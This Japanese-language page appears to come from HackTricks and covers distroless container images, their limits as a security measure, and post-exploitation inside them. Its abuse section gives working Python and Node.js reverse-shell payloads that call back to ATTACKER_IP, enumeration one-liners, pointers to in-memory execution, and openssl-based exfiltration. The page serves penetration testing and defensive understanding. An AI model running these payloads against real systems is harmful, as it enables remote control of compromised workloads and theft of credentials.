# <span class="translation-source-anchor" id="distroless-containers"></span>Distrolessコンテナ

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

**Distroless**コンテナイメージには、**特定のアプリケーションを実行するために必要な最小限のランタイムコンポーネント**が含まれます。一方で、パッケージマネージャー、シェル、多数の汎用ユーザーランドユーティリティといった、通常のディストリビューションのツール類は意図的に取り除かれています。実際には、Distrolessイメージに含まれるのは、アプリケーションのバイナリまたはランタイム、共有ライブラリ、証明書バンドル、そしてごく小規模なファイルシステム構成のみであることがよくあります。<sup>[[1]](#references)</sup>

Distrolessの要点は、新しいカーネル分離プリミティブではないということです。Distrolessは**イメージ設計の戦略**です。コンテナをカーネルがどのように分離するかではなく、コンテナのファイルシステムの**内部**で何が利用できるかを変えます。この違いは重要です。Distrolessは主に、コード実行を奪われた後に攻撃者が利用できるものを減らすことで、環境を強化するからです。名前空間、seccomp、ケーパビリティ、AppArmor、SELinux、その他のランタイム分離メカニズムを置き換えるものではありません。

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Distrolessが使われる理由

Distrolessイメージは主に、次のものを減らすために使われます。

- イメージサイズ
- イメージの運用上の複雑さ
- 脆弱性を含む可能性のあるパッケージやバイナリの数
- 侵害後に攻撃者がデフォルトで利用できるツールの数

そのため、Distrolessイメージは本番環境でのアプリケーションデプロイに広く使われています。シェルもパッケージマネージャーも、汎用ツールもほとんど含まないコンテナは、通常、運用面で把握しやすく、侵害後に対話的に悪用されにくくなります。

よく知られたDistroless系イメージファミリーの例：

- GoogleのDistrolessイメージ<sup>[[1]](#references)</sup>
- Chainguardの強化済み／最小構成イメージ<sup>[[2]](#references)</sup>

ワークロードにシェルが含まれているかを確認する際は、正確なイメージタグを確認してください。[Google Distrolessのデバッグイメージ](https://github.com/GoogleContainerTools/distroless#debug-images)には、`:debug`や`:debug-nonroot`のバリアントを含め、BusyBoxシェルが含まれています。これらのバリアントはトラブルシューティング用に使い、本番ワークロードをシェルなしで実行する場合は、対応するデバッグなしイメージを選んでください。

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Distrolessが意味しないこと

Distrolessコンテナは、次のものを**自動的に**満たすわけではありません。

- rootlessである
- 非特権である
- 自動的に読み取り専用になる
- seccomp、AppArmor、またはSELinuxによって自動的に保護される
- コンテナエスケープから自動的に保護される

`--privileged`、ホスト名前空間の共有、危険なバインドマウント、またはマウントされたランタイムソケットを使って、distrolessイメージを実行することは可能です。その場合、イメージは最小限でも、コンテナは依然として壊滅的に安全でない可能性があります。Distrolessが変えるのは**ユーザーランドの攻撃対象領域**であり、**カーネルの信頼境界**ではありません。

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>一般的な運用上の特徴

distrolessコンテナを侵害したとき、まず気づくのは、よくある前提が通用しなくなることです。`sh`も`bash`も`ls`も`id`も`cat`もなく、場合によっては、普段の手法が想定するように動作するlibcベースの環境すらありません。ツールがないため、デバッグ、インシデント対応、侵害後の活動が異なるものになり、これは攻撃側と防御側の両方に影響します。

よく見られるパターンは次のとおりです。

- アプリケーションのランタイムは存在するが、それ以外はほとんど存在しない
- シェルがないため、シェルベースのペイロードは失敗する
- ヘルパーバイナリがないため、一般的な列挙用ワンライナーは失敗する
- 読み取り専用rootfsや、書き込み可能なtmpfsの場所での`noexec`など、ファイルシステムの保護機能も備わっていることがよくある

こうした特徴の組み合わせから、「distrolessの武器化」がよく話題になります。

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distrolessと侵害後の活動

distroless環境における攻撃側の主な課題は、必ずしも最初のRCEとは限りません。その後に何が起きるかが問題になることがよくあります。侵害されたワークロードで、Python、Node.js、Java、Goなどの言語ランタイム上でコードを実行できるなら、任意のロジックを実行できる可能性がありますが、他のLinuxターゲットで一般的な、通常のシェル中心のワークフローは使えません。

つまり、侵害後の活動は多くの場合、次の3つの方向のいずれかに移ります。

1. 既存の言語ランタイムを直接**利用して**、環境を列挙したり、ソケットを開いたり、ファイルを読み取ったり、追加のペイロードを配置したりする。
2. ファイルシステムが読み取り専用であるか、書き込み可能な場所が`noexec`でマウントされている場合は、**独自のツールをメモリに取り込む**。
3. アプリケーションやその依存関係に、予想外に役立つものが含まれている場合は、**イメージ内にすでに存在するバイナリを悪用する**。

## <span class="translation-source-anchor" id="abuse"></span>悪用

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>すでに存在するランタイムを列挙する

多くのdistrolessコンテナにはシェルがありませんが、アプリケーションのランタイムは存在します。対象がPythonサービスならPythonがあり、Node.jsならNodeがあります。これだけで、`/bin/sh`を一度も起動せずに、ファイルの列挙、環境変数の読み取り、リバースシェルの起動、メモリ上での実行準備を行うのに十分な機能が得られることもよくあります。

Pythonを使った簡単な例：

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Node.jsを使った簡単な例：

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- 環境変数の取得。多くの場合、認証情報やサービスのエンドポイントも含まれる
- `/bin/ls`を使わずにファイルシステムを列挙
- 書き込み可能なパスとマウントされたシークレットの特定

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>`/bin/sh`を使わない対話型ランタイム

イメージに`sh`も`bash`も含まれていない場合、従来型のシェルベースのリバースシェルは失敗します。その場合は、存在しないシェルを起動するのではなく、インストール済みの言語ランタイムで対話型セッションを公開します。

たとえば、次のPythonペイロードは、ソケット経由で対話型のPythonコンソールにリダイレクトします。

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

同等のNode.jsの方法では、ソケット経由で受信したJavaScriptを評価できます。これはJavaScriptのREPLであり、オペレーティングシステムのシェルではありません。ファイルシステム、プロセス、ネットワークの操作はNodeのAPIを通じて行う必要があります。

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

どちらの例も外向きの接続と利用可能なインタープリターが必要で、提供される機能はそのインタープリターが公開するものに限られます。

イメージに予想外に`/bin/sh`が含まれている場合は、従来型のインタープリターを利用したシェルペイロードも引き続き有用です。これらは真にシェル不要の方法ではないため、別途示します。

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

古いPythonのコマンドループ方式も、`/bin/sh`はあるものの対話型PTYが使いにくい場合に有用です。実際の依存関係を明示するため、ここではそのまま掲載しています。`subprocess.run(..., shell=True)`はシステムシェルを呼び出すため、**シェル不要**の手法ではありません。

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>完全な例：シェル不要のPythonコマンドループ

イメージにPythonはあってもシェルがまったくない場合でも、ローカルのPython REPLを使ってファイルシステム、環境、ネットワークを調査できます。

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

このループは`/bin/sh`を呼び出しません。Pythonの式や文を直接評価するため、シェルコマンドではなくPython APIを使って操作する必要があります。こうした制約はありますが、基本的なシェルがもたらす効果の多くは依然として得られます。ファイルシステムや環境の列挙、データへのアクセス、ネットワーク通信、インストール済みランタイムを介した追加ペイロードの準備が可能です。

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>メモリ上でのツール実行

distrolessイメージには、次のようなものが組み合わされていることがよくあります。

- `readOnlyRootFilesystem: true`
- 書き込み可能だが`noexec`のtmpfs（`/dev/shm`など）
- パッケージ管理ツールがないこと

この組み合わせでは、「バイナリをディスクにダウンロードして実行する」という従来の手法は信頼性に欠けます。そうした場合、メモリ上で実行する手法が主な解決策になります。

その専用ページはこちらです：

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

特に関連性の高い手法は次のとおりです：

- スクリプト実行環境を介した`memfd_create` + `execve`<sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Python、Node.js、PHPのサービスでは、テンプレートインジェクション、プロトタイプ汚染、安全でない評価処理など、アプリケーションの脆弱性が侵入の足がかりになることがあります。プロセス内でコード実行が可能になれば、`/proc/self/mem`を使う手法により、シェルやディスク上の実行ファイルを使わずにローダーを実行できる場合があります。これはあくまでコンテナプロセスのIDでの実行です。コンテナから脱出するには、別途、ランタイムまたはホスト境界の弱点が必要です。前提条件については、[読み取り専用/noexec/distroless環境での手法](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md)を参照してください。

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>イメージ内にすでに存在するバイナリ

distrolessイメージの中にも、運用上必要なバイナリが含まれていて、侵害後に役立つことがあります。よく見られる例の一つが`openssl`です。アプリケーションによっては、暗号化やTLS関連の処理に必要となるためです。

手早く探すには、次のパターンを使います：

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

`openssl`が存在する場合、次の用途に使える可能性があります：

- 外部へのTLS接続
- 許可された送信経路を介したデータの持ち出し
- エンコードまたは暗号化したデータにペイロードを格納してステージングする

具体的にどのような悪用が可能かは、実際に何がインストールされているかによります。ただし、一般にdistrolessは「ツールがまったくない」という意味ではなく、「通常のディストリビューションイメージよりもツールがはるかに少ない」という意味です。

## <span class="translation-source-anchor" id="checks"></span>確認項目

これらの確認の目的は、実際にそのイメージがdistrolessなのか、また侵害後に利用できるランタイムや補助バイナリが残っているかを見極めることです。

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

注目すべき点：

- シェルがなくてもPythonやNodeなどのランタイムが存在する場合は、ランタイムを利用した実行に切り替えて侵害後の操作を進める必要があります。
- ルートファイルシステムが読み取り専用で、`/dev/shm`は書き込み可能でも`noexec`の場合、メモリ上で実行する手法がより重要になります。
- `openssl`、`busybox`、`java`などのヘルパーバイナリが存在すれば、さらにアクセスを得るための足掛かりとして十分な機能を提供する可能性があります。

## <span class="translation-source-anchor" id="runtime-defaults"></span>実行時のデフォルト設定

| イメージ／プラットフォームの種類 | デフォルトの状態 | 典型的な挙動 | よくある手動での弱体化 |
| --- | --- | --- | --- |
| Google Distrolessスタイルのイメージ | 設計上、最小限のユーザーランド | シェルもパッケージマネージャーもなく、アプリケーション／ランタイムの依存関係のみ | デバッグ用レイヤーやサイドカーのシェルを追加する、busyboxやツールをコピーして持ち込む |
| Chainguardの最小イメージ | 設計上、最小限のユーザーランド | パッケージの範囲を縮小し、多くの場合、単一のランタイムまたはサービスに特化 | `:latest-dev`やデバッグ用バリアントを使用する、ビルド時にツールをコピーする |
| Distrolessイメージを使うKubernetesワークロード | Podの設定による | Distrolessが影響するのはユーザーランドのみであり、Podのセキュリティ態勢は引き続きPod仕様とランタイムのデフォルト設定に左右されます | エフェメラルデバッグコンテナ、ホストマウント、特権Pod設定を追加する |
| Distrolessイメージを実行するDocker／Podman | 実行フラグによる | ファイルシステムは最小限ですが、ランタイムのセキュリティは引き続きフラグとデーモン設定に左右されます | `--privileged`、ホスト名前空間の共有、ランタイムソケットのマウント、書き込み可能なホストバインド |

重要なのは、Distrolessは**イメージの特性**であり、ランタイムでの保護ではないという点です。その価値は、侵害後にファイルシステム内で利用できるものを減らすことにあります。ビルドツールを最終イメージに含めない方法として、マルチステージビルドがよく使われます。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>関連ページ

distroless環境で一般的に必要となる、ファイルシステムおよびメモリ実行のバイパスについて:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

distrolessワークロードにも依然として適用される、コンテナランタイム、ソケット、マウントの悪用について:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [GoogleContainerTools - Distrolessコンテナイメージ](https://github.com/GoogleContainerTools/distroless)
- [2] [Chainguard Imagesのドキュメント](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - Linuxマニュアルページ](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
